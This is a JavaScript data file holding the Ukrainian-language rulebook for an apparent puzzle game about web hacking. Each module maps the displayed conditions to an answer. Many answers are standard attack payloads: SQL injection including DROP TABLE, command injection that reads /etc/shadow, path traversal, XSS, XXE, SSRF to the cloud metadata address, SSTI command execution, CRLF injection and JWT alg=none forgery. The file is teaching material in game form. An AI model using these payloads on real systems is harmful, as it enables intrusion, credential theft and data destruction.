// src/data/manualSections.js

export const MANUAL_SECTIONS = [
  // ============================================
  // 0. ЗАГАЛЬНІ ПРАВИЛА
  // ============================================
  {
    category: 'general',
    title: '0. ЗАГАЛЬНІ ПРАВИЛА',
    color: 'white',
    borderColor: 'gray-700',
    rules: [
      'Кожен модуль працює за власним набором правил.',
      'У межах одного модуля читай правила ЗВЕРХУ ВНИЗ і виконуй ПЕРШЕ правило, яке підходить.',
      'Якщо модуль має кілька етапів - інформація з попередніх етапів може бути важливою.'
    ]
  },

  // ============================================
  // 1. URL ПАРАМЕТРИ
  // ============================================
  {
    category: 'url',
    title: '1. МОДУЛЬ «URL-ПАРАМЕТРИ»',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'На модулі показано повний URL з протоколом, шляхом і параметрами.',
      'Визнач протокол: HTTP чи HTTPS.',
      'Порахуй кількість параметрів після ? (розділених &).',
      {
        condition: 'Якщо параметрів НЕМАЄ (у URL немає ?):',
        nested: [
          { text: 'Якщо шлях містить admin → додати ?override=superadmin&bypass=true' },
          { text: 'Інакше → додати ?bypass=admin&debug=1' }
        ]
      },
      {
        condition: 'Якщо параметрів БІЛЬШЕ ТРЬОХ АБО протокол HTTPS:',
        nested: [
          { text: 'Якщо є admin=false → змінити на admin=true' },
          { text: 'Інакше, якщо є isAdmin=false → змінити на isAdmin=true' },
          { text: 'Інакше, якщо є role=user → змінити на role=admin' },
          { text: 'Інакше, якщо є mode=guest або mode=basic → змінити на mode=superuser' },
          { text: 'Інакше → додати параметр debug=1' }
        ]
      },
      {
        condition: 'Якщо параметрів ВІД ОДНОГО ДО ТРЬОХ І протокол HTTP:',
        nested: [
          { text: 'Якщо є access=limited або access=basic → змінити на access=root' },
          { text: 'Якщо будь-який параметр містить цифру 0 → додати &elevated=true' },
          { text: 'Якщо шлях містить profile і є числовий параметр id → збільшити його значення на 1' },
          { text: 'Інакше → додати в кінець &bypass=admin' }
        ]
      },
      {
        condition: 'Якщо в URL є підрядок "api":',
        nested: [
          { text: 'Якщо є параметр page= → змінити його значення на 0' },
          { text: 'Якщо є параметр id= → змінити його значення на 1' }
        ]
      },
      'Модуль знешкоджено, коли введено ПОВНИЙ оновлений URL.'
    ]
  },

  // ============================================
  // 2. HTML КОМЕНТАР
  // ============================================
  {
    category: 'html',
    title: '2. МОДУЛЬ «HTML-КОМЕНТАР (ПАРОЛЬ)»',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'На модулі показано фрагмент HTML-коду: теги, атрибути та коментарі <!-- ... -->.',
      'Порахуй, скільки рядків коду показано.',
      'Визнач, чи є хоч один тег з атрибутом id.',
      {
        condition: 'Якщо рядків БІЛЬШЕ 7 та Є атрибут id:',
        nested: [
          { text: 'Знайти коментар, що містить TODO: або FIXME:' },
          { text: 'Якщо в коментарі дві й більше двокрапки : — пароль це слово між ПЕРШОЮ І ДРУГОЮ двокрапками' },
          { text: 'Якщо тільки одна двокрапка — пароль це ТРЕТЄ СЛОВО після двокрапки' }
        ]
      },
      {
        condition: 'Якщо рядків ВІД 4 ДО 7 АБО атрибута id немає:',
        nested: [
          { text: 'Знайти коментар із DEBUG:' },
          { text: 'Якщо DEBUG: на початку коментаря — пароль це весь текст після двокрапки' },
          { text: 'Якщо DEBUG всередині тексту — пароль це перше слово після DEBUG' }
        ]
      },
      {
        condition: 'Якщо рядків МЕНШЕ 4:',
        nested: [
          { text: 'Знайти коментар з PASSWORD:, PASS: або SECRET:' },
          { text: 'Пароль — це все після двокрапки, але з цього тексту ПОВНІСТЮ ВИДАЛЯЮТЬСЯ ВСІ ЦИФРИ' },
          { text: 'Пробіли на початку і в кінці видаляються' }
        ]
      },
      {
        condition: 'Якщо жоден із маркерів не знайдено:',
        text: 'Взяти перший коментар зверху. Пароль — перше слово довжиною більше 5 символів.'
      },
      'Пароль вводиться без лапок і без <!-- -->.'
    ]
  },

  // ============================================
  // 3. COOKIE
  // ============================================
  {
    category: 'cookie',
    title: '3. МОДУЛЬ «COOKIE»',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Показано один заголовок Set-Cookie: зі значенням cookie.',
      'Визнач, чи присутні прапорці HttpOnly, Secure, SameSite.',
      'Знайди поля role, access, privilege (якщо вони є).',
      {
        condition: 'Якщо Є І HttpOnly, І Secure:',
        nested: [
          { text: 'якщо role=user → замінити на role=superadmin' },
          { text: 'інакше, якщо access=basic або access=limited → замінити на access=unrestricted' },
          { text: 'якщо SameSite=Lax → змінити на SameSite=None' },
          { text: 'якщо жодна з умов не спрацювала → додати ; privilege=high' }
        ]
      },
      {
        condition: 'Якщо Є ТІЛЬКИ HttpOnly (без Secure):',
        nested: [
          { text: 'якщо role=user → змінити на role=admin' },
          { text: 'якщо access=basic → змінити на access=pro' },
          { text: 'якщо access=limited → змінити на access=root' }
        ]
      },
      {
        condition: 'Якщо HttpOnly ВІДСУТНІЙ:',
        nested: [
          { text: 'Порахувати кількість символів ; у всьому значенні cookie' },
          { text: 'Якщо кількість ПАРНА: якщо role вже існує → поставити role=admin; інакше додати в кінець ; role=admin' },
          { text: 'Якщо кількість НЕПАРНА: якщо access вже існує → поставити access=root; інакше додати в кінець ; access=root' }
        ]
      },
      {
        condition: 'Якщо імʼя cookie містить test або beta:',
        text: 'Додатково в кінець cookie додати ; env=prod (якщо такого параметра ще немає).'
      }
    ]
  },

  // ============================================
  // 4. SQL INJECTION
  // ============================================
  {
    category: 'sql-login',
    title: '4. МОДУЛЬ «SQL INJECTION: ФОРМА ЛОГІНУ»',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Показано: тип бази даних (MySQL, PostgreSQL, MSSQL) і SERVER ID.',
      {
        condition: "Якщо BACKEND = MySQL і SERVER ID містить літеру 'A':",
        payload: "admin' OR '1'='1'--"
      },
      {
        condition: 'Якщо BACKEND = PostgreSQL АБО остання цифра SERVER ID парна:',
        payload: "admin'--"
      },
      {
        condition: 'Якщо BACKEND = MSSQL і SERVER ID починається з цифри:',
        payload: "admin'; DROP TABLE users--"
      },
      {
        condition: 'В усіх інших випадках:',
        payload: "' OR 1=1--"
      }
    ]
  },

  // ============================================
  // 5. COMMAND INJECTION
  // ============================================
  {
    category: 'cmd',
    title: '5. МОДУЛЬ «COMMAND INJECTION: УТИЛІТА BACKUP»',
    color: 'yellow-300',
    borderColor: 'yellow-700',
    rules: [
      'Показано: ОС (Linux/Windows), оболонка (Bash/PowerShell/cmd), рівень прав (Root/Admin/Standard).',
      {
        condition: 'Якщо ОС = Linux і оболонка = Bash:',
        nested: [
          { condition: 'при правах Root:', payload: 'file.txt; cat /etc/shadow' },
          { condition: 'при правах Standard:', payload: 'file.txt && cat /home/*/flag.txt' }
        ]
      },
      {
        condition: 'Якщо ОС = Windows (cmd.exe):',
        payload: 'file.txt & type C:\\flag.txt'
      },
      {
        condition: 'Якщо оболонка = PowerShell:',
        payload: 'file.txt; Get-Content flag.txt'
      }
    ]
  },

  // ============================================
  // 6. PATH TRAVERSAL
  // ============================================
  {
    category: 'path',
    title: '6. МОДУЛЬ «PATH TRAVERSAL»',
    color: 'red-400',
    borderColor: 'red-700',
    rules: [
      'Показано: серійний номер (літери й цифри).',
      'ОБЧИСЛЕННЯ СУМИ:',
      'Кожна літера переводиться в номер: A=1, B=2, ..., Z=26.',
      'Кожна цифра береться за своїм значенням.',
      'Усі числа підсумовуються → виходить СУМА серійного номера.',
      {
        condition: 'Якщо сума ПАРНА:',
        payload: '../../../etc/passwd'
      },
      {
        condition: 'Якщо сума НЕПАРНА:',
        payload: '../../../../etc/shadow'
      }
    ]
  },

  // ============================================
  // 7. XSS
  // ============================================
  {
    category: 'xss',
    title: '7. МОДУЛЬ «XSS: ALERT(1)»',
    color: 'yellow-300',
    borderColor: 'yellow-700',
    rules: [
      'Показано: тип поля (text/search/url) і чи блокується слово script.',
      {
        condition: 'Якщо Є фільтр на слово script і поле типу text:',
        payload: '"><img src=x onerror=alert(1)>'
      },
      {
        condition: 'Якщо Є фільтр на слово script і поле типу search:',
        payload: '<svg onload=alert(1)>'
      },
      {
        condition: 'Якщо фільтра на script НЕМАЄ (тип поля не url):',
        payload: '<script>alert(1)</script>'
      },
      {
        condition: 'Якщо поле типу url:',
        payload: 'javascript:alert(1)'
      }
    ]
  },

  // ============================================
  // 8. IDOR
  // ============================================
  {
    category: 'idor',
    title: '8. МОДУЛЬ «IDOR: ЧУЖИЙ ПРОФІЛЬ»',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Модуль працює з URL, де міститься id або user_id, і показує HTTP-метод.',
      {
        condition: 'Якщо в URL є підрядок "api" і метод = GET:',
        nested: [
          { text: 'Якщо є параметр id= → встановити id=1' },
          { text: 'Якщо id немає, але є user_id → встановити user_id=1' }
        ]
      },
      {
        condition: 'Якщо в URL є "api" і метод = POST:',
        nested: [
          { text: 'Якщо тіло запиту — JSON із user_id → встановити user_id: 1' },
          { text: 'Якщо user_id немає — додати поле user_id=1' }
        ]
      },
      {
        condition: 'Якщо в URL немає "api":',
        nested: [
          { text: 'Взяти всі числа в URL' },
          { text: 'Якщо хоч одне число містить цифру ≥ 5 → усі такі числа замінити на 0' },
          { text: 'Якщо всі цифри < 5 → останнє число в URL змінити на 1' }
        ]
      }
    ]
  },

  // ============================================
  // 9. JWT
  // ============================================
  {
    category: 'jwt',
    title: '9. МОДУЛЬ «JWT: ПІДМІНА РОЛІ»',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Показано декодовані частини JWT: Header (JSON із полем alg, іноді kid) і Payload.',
      {
        condition: 'Якщо alg = HS256 і в payload Є поле exp:',
        nested: [
          { text: 'role встановити на "admin"' },
          { text: 'До значення exp додати 1000' },
          { text: 'Якщо є isAdmin: false → змінити на true' }
        ]
      },
      {
        condition: 'Якщо alg = RS256:',
        nested: [
          { text: 'У header змінити alg на "none"' },
          { text: 'Видалити поле kid, якщо воно є' },
          { text: 'У payload встановити role: "admin"' }
        ]
      },
      {
        condition: 'Якщо alg = HS256 і поля exp НЕМАЄ:',
        nested: [
          { text: 'Лише встановити role: "admin"' },
          { text: 'Якщо є поле admin: false → змінити на true' }
        ]
      },
      {
        condition: 'В усіх інших випадках:',
        text: 'У payload додати або змінити поле "admin": true'
      }
    ]
  },

  // ============================================
  // 10. FILE INCLUDE
  // ============================================
  {
    category: 'file',
    title: '10. МОДУЛЬ «FILE INCLUDE: config.php»',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Модуль містить параметр file= із відносним шляхом.',
      {
        condition: 'Якщо параметр дозволяє підставляти локальні файли:',
        payload: '../../config.php'
      },
      {
        condition: 'Якщо в описі згадано резервні копії або backup:',
        payload: '../backup/config.php'
      }
    ]
  },

  // ============================================
  // 11. CSRF
  // ============================================
  {
    category: 'csrf',
    title: '11. МОДУЛЬ «CSRF: ПІДМІНА ТОКЕНА»',
    color: 'purple-400',
    borderColor: 'purple-700',
    rules: [
      'Показано форму з параметром csrf_token та інформацією: довжина токена, перший символ, тип символів.',
      {
        condition: 'Якщо довжина токена ≥ 32 символи і перший символ у діапазоні A–F:',
        payload: 'csrf_token=00000000000000000000000000000000'
      },
      {
        condition: 'Якщо токен коротший за 16 символів:',
        payload: 'csrf_token=admin_bypass_2024'
      },
      {
        condition: 'Якщо токен складається тільки з цифр:',
        payload: 'csrf_token=12345'
      },
      {
        condition: 'В інших випадках:',
        text: 'параметр csrf_token просто видаляється з форми/запиту.'
      }
    ]
  },

  // ============================================
  // 12. SSRF
  // ============================================
  {
    category: 'ssrf',
    title: '12. МОДУЛЬ «SSRF: ЗАПИТ ДО ВНУТРІШНІХ РЕСУРСІВ»',
    color: 'orange-400',
    borderColor: 'orange-700',
    rules: [
      'Показано: INTERNAL NETWORK (ENABLED/DISABLED), FIREWALL STATUS (ENABLED/DISABLED), PORT.',
      {
        condition: 'Якщо INTERNAL NETWORK = ENABLED:',
        payload: 'http://localhost/admin'
      },
      {
        condition: 'Якщо FIREWALL STATUS = DISABLED:',
        payload: 'http://127.0.0.1:[PORT]/flag',
        extra: '([PORT] — вказаний номер порту; якщо порт не заданий, прийняти 80)'
      },
      {
        condition: 'В інших випадках:',
        payload: 'http://169.254.169.254/latest/meta-data/'
      }
    ]
  },

  // ============================================
  // 13. XXE
  // ============================================
  {
    category: 'xxe',
    title: '13. МОДУЛЬ «XXE: XML EXTERNAL ENTITY»',
    color: 'pink-400',
    borderColor: 'pink-700',
    rules: [
      'Показано: PARSER VERSION і VALIDATION (enabled/disabled).',
      {
        condition: 'Якщо VERSION < 2.0 і VALIDATION = disabled:',
        payload: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
        extra: 'У самому XML у полі вставити &xxe;'
      },
      {
        condition: 'В інших випадках:',
        payload: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/resource=flag.txt">]>',
        extra: 'Також у полі XML використати &xxe;'
      }
    ]
  },

  // ============================================
  // 14. LDAP
  // ============================================
  {
    category: 'ldap',
    title: '14. МОДУЛЬ «LDAP INJECTION: КОРПОРАТИВНА ДИРЕКТОРІЯ»',
    color: 'cyan-400',
    borderColor: 'cyan-700',
    rules: [
      'Показано тип директорії: Active Directory, OpenLDAP або інший.',
      {
        condition: 'Якщо DIRECTORY TYPE = Active Directory:',
        payload: '*)(objectClass=*'
      },
      {
        condition: 'Якщо DIRECTORY TYPE = OpenLDAP:',
        payload: 'admin)(&(password=*'
      },
      {
        condition: 'Інший або невідомий тип:',
        payload: '*)(cn=admin'
      }
    ]
  },

  // ============================================
  // 15. NoSQL
  // ============================================
  {
    category: 'nosql',
    title: '15. МОДУЛЬ «NoSQL INJECTION: MongoDB»',
    color: 'lime-400',
    borderColor: 'lime-700',
    rules: [
      'Модуль працює з MongoDB і приймає або JSON, або текст.',
      {
        condition: 'Якщо поле вводу приймає JSON:',
        payload: '{"$gt": ""} або {"$ne": "wrongpass"}'
      },
      {
        condition: 'Якщо поле вводу очікує звичайний текст:',
        payload: "admin'||'1'=='1"
      }
    ]
  },

  // ============================================
  // 16. SSTI
  // ============================================
  {
    category: 'ssti',
    title: '16. МОДУЛЬ «SSTI: TEMPLATE INJECTION»',
    color: 'rose-400',
    borderColor: 'rose-700',
    rules: [
  'Показано TEMPLATE ENGINE: Jinja2, Twig, Freemarker або інший.',
  {
    condition: 'Якщо Jinja2:',
    text: 'Тестовий payload: {{7*7}} (повинен дати 49). Для отримання секретів → використовуються змінні конфігурації.'
  },
  {
    condition: 'Якщо Twig:',
    payload: '{{_self.env...}}'
  },
  {
    condition: 'Якщо Freemarker:',
    payload: '${"...Execute"?new()("cat flag.txt")}'
  },
  {
    condition: 'Якщо двигун невідомий:',
    text: 'Спочатку пробується {{7*7}}. Якщо не працює — пробується ${7*7}.'
  }
]},
// ============================================
// 17. MASS ASSIGNMENT
// ============================================
{
category: 'mass-assign',
title: '17. МОДУЛЬ «MASS ASSIGNMENT: ДОДАТКОВІ ПОЛЯ»',
color: 'teal-400',
borderColor: 'teal-700',
rules: [
'Модуль показує JSON-відповідь сервера з полями користувача: "role", "isAdmin", "permissions".',
'Якщо у відповіді є "role":"user" → у запиті встановити role=admin.',
'Якщо є "isAdmin":false → у запиті встановити isAdmin=true.',
'Якщо є "permissions":[] → у запиті встановити permissions=["admin"].',
'Допускається змінювати одразу кілька полів.'
]
},
// ============================================
// 18. PROTOTYPE POLLUTION
// ============================================
{
category: 'proto',
title: '18. МОДУЛЬ «PROTOTYPE POLLUTION: JavaScript»',
color: 'violet-400',
borderColor: 'violet-700',
rules: [
"Модуль приймає JSON-об'єкт, який буде злитий у глобальний об'єкт.",
{
text: 'Через proto:',
payload: '{"proto": {"isAdmin": true}}'
},
{
text: 'Або через constructor:',
payload: '{"constructor": {"prototype": {"isAdmin": true}}}'
}
]
},
// ============================================
// 19. RATE LIMIT
// ============================================
{
category: 'rate-limit',
title: '19. МОДУЛЬ «RATE LIMIT BYPASS: ОБХІД ОБМЕЖЕНЬ»',
color: 'sky-400',
borderColor: 'sky-700',
rules: [
'Показано, чи підтримується заголовок X-Forwarded-For.',
{
condition: 'Якщо X-Forwarded-For підтримується:',
payload: 'X-Forwarded-For: 1.2.3.4',
extra: '(допускається змінювати IP на кожну спробу)'
},
{
condition: 'Якщо X-Forwarded-For не підтримується:',
payload: 'X-Originating-IP: 5.6.7.8',
extra: 'або змінити User-Agent'
}
]
},
// ============================================
// 20. HTTP HEADER INJECTION
// ============================================
{
category: 'header-inject',
title: '20. МОДУЛЬ «HTTP HEADER INJECTION»',
color: 'amber-400',
borderColor: 'amber-700',
rules: [
'Показано: SERVER TYPE і WAF (ENABLED/DISABLED).',
{
condition: 'Якщо WAF = ENABLED:',
payload: '/home%0aSet-Cookie:admin=true',
extra: '(лише LF - %0a)'
},
{
condition: 'Якщо WAF вимкнено:',
payload: '/home%0d%0aSet-Cookie:%20admin=true',
extra: '(CRLF injection)'
}
]
},
// ============================================
// 21. BRUTE FORCE PIN (НОВИЙ)
// ============================================
{
category: 'brute-pin',
title: '21. МОДУЛЬ «BRUTE FORCE PIN: ПОСЛІДОВНІСТЬ»',
color: 'indigo-400',
borderColor: 'indigo-700',
rules: [
'Багатораундовий модуль у стилі "Memory". Складається з ТРЬОХ ЕТАПІВ.',
'На модулі є дисплей з числом від 1 до 4 і під ним — 4 різні PIN-коди (позиції 1, 2, 3, 4).',
'Будь-яка помилка скидає модуль на Етап 1.',
'Якщо однакові значення PIN зустрічаються — завжди обирається найлівіший.',
{
condition: 'ЕТАП 1:',
nested: [
{ condition: 'Якщо дисплей = 1:', text: 'натиснути PIN на позиції 2' },
{ condition: 'Якщо дисплей = 2:', text: 'натиснути PIN на позиції 4' },
{ condition: 'Якщо дисплей = 3:', text: 'натиснути найбільший за значенням PIN' },
{ condition: 'Якщо дисплей = 4:', text: 'натиснути найменший за значенням PIN' }
]
},
'ЗАПАМʼЯТАТИ: позицію PIN, значення PIN, число на дисплеї Етапу 1.',
{
condition: 'ЕТАП 2:',
nested: [
{ condition: 'Якщо дисплей = 1:', text: 'натиснути PIN на тій самій позиції, що й на Етапі 1' },
{ condition: 'Якщо дисплей = 2:', text: 'натиснути PIN із тим самим значенням, що було на Етапі 1' },
{ condition: 'Якщо дисплей = 3:', text: 'натиснути PIN на позиції 1' },
{ condition: 'Якщо дисплей = 4:', text: 'натиснути PIN на позиції, яка дорівнює числу на дисплеї Етапу 1' }
]
},
'ЗАПАМʼЯТАТИ: позицію PIN, значення PIN, число на дисплеї Етапу 2.',
{
condition: 'ЕТАП 3 (ФІНАЛЬНИЙ):',
nested: [
{ condition: 'Якщо дисплей = 1:', text: 'натиснути PIN із тим самим значенням, що на Етапі 2' },
{ condition: 'Якщо дисплей = 2:', text: 'натиснути PIN на тій самій позиції, що й на Етапі 2' },
{ condition: 'Якщо дисплей = 3:', text: 'натиснути PIN на позиції, яка дорівнює числу на дисплеї Етапу 2' },
{ condition: 'Якщо дисплей = 4:', text: 'натиснути PIN із тим самим значенням, що на Етапі 1' }
]
}
]
},
// ============================================
// 22. COOKIE-ЛАНЦЮГ (НОВИЙ)
// ============================================
{
category: 'cookie-chain',
title: '22. МОДУЛЬ «COOKIE-ЛАНЦЮГ»',
color: 'emerald-400',
borderColor: 'emerald-700',
rules: [
'Модуль складається з ТРЬОХ ПОСЛІДОВНИХ ХВИЛЬ: COOKIE #1, #2, #3.',
'Після правильної зміни поточного COOKIE модуль переходить до наступного.',
'Помилка на будь-якій хвилі повертає модуль до COOKIE #1.',
'Необхідно запамʼятовувати, які поля змінювалися на попередніх хвилях (role, access, інші).',
{
condition: 'ХВИЛЯ 1 — COOKIE #1:',
nested: [
{ condition: 'Якщо у COOKIE #1 є role=user:', text: 'змінити на role=admin; вважати, що змінювалось поле role' },
{ condition: 'Інакше, якщо є access=basic або access=limited:', text: 'змінити на access=root; вважати, що змінювалось поле access' },
{ condition: 'Якщо ні role=user, ні access немає:', text: 'додати в кінець ; priority=high; вважати, що змінювалось поле priority' }
]
},
{
condition: 'ХВИЛЯ 2 — COOKIE #2 (залежить від Хвилі 1):',
nested: [
{ condition: 'Якщо на Хвилі 1 змінювалось поле role:', text: 'у COOKIE #2 встановити access=unrestricted' },
{ condition: 'Якщо на Хвилі 1 змінювалось поле access:', text: 'у COOKIE #2 встановити role=superadmin' },
{ condition: 'Якщо на Хвилі 1 змінювалось інше поле:', text: 'у COOKIE #2 додати ; HttpOnly; Secure' }
]
},
{
condition: 'ХВИЛЯ 3 — COOKIE #3 (використовуються ВСІ попередні зміни):',
nested: [
{ condition: 'Якщо на будь-якій попередній хвилі змінювалось role:', text: 'у COOKIE #3 встановити role=superadmin' },
{ condition: 'Якщо змінювалось access:', text: 'у COOKIE #3 встановити access=root' },
{ condition: 'Якщо І role, І access змінювались:', text: 'додатково додати ; audit=enabled' },
{ condition: 'Якщо НЕ змінювався ні role, ні access:', text: 'перетворити COOKIE #3 на: maintenance=true (усі інші параметри скинути)' }
]
}
]
}
];
export function getManualSection(category) {
return MANUAL_SECTIONS.find(section => section.category === category) || null;
}
export function getAllManualSections() {
return MANUAL_SECTIONS;
}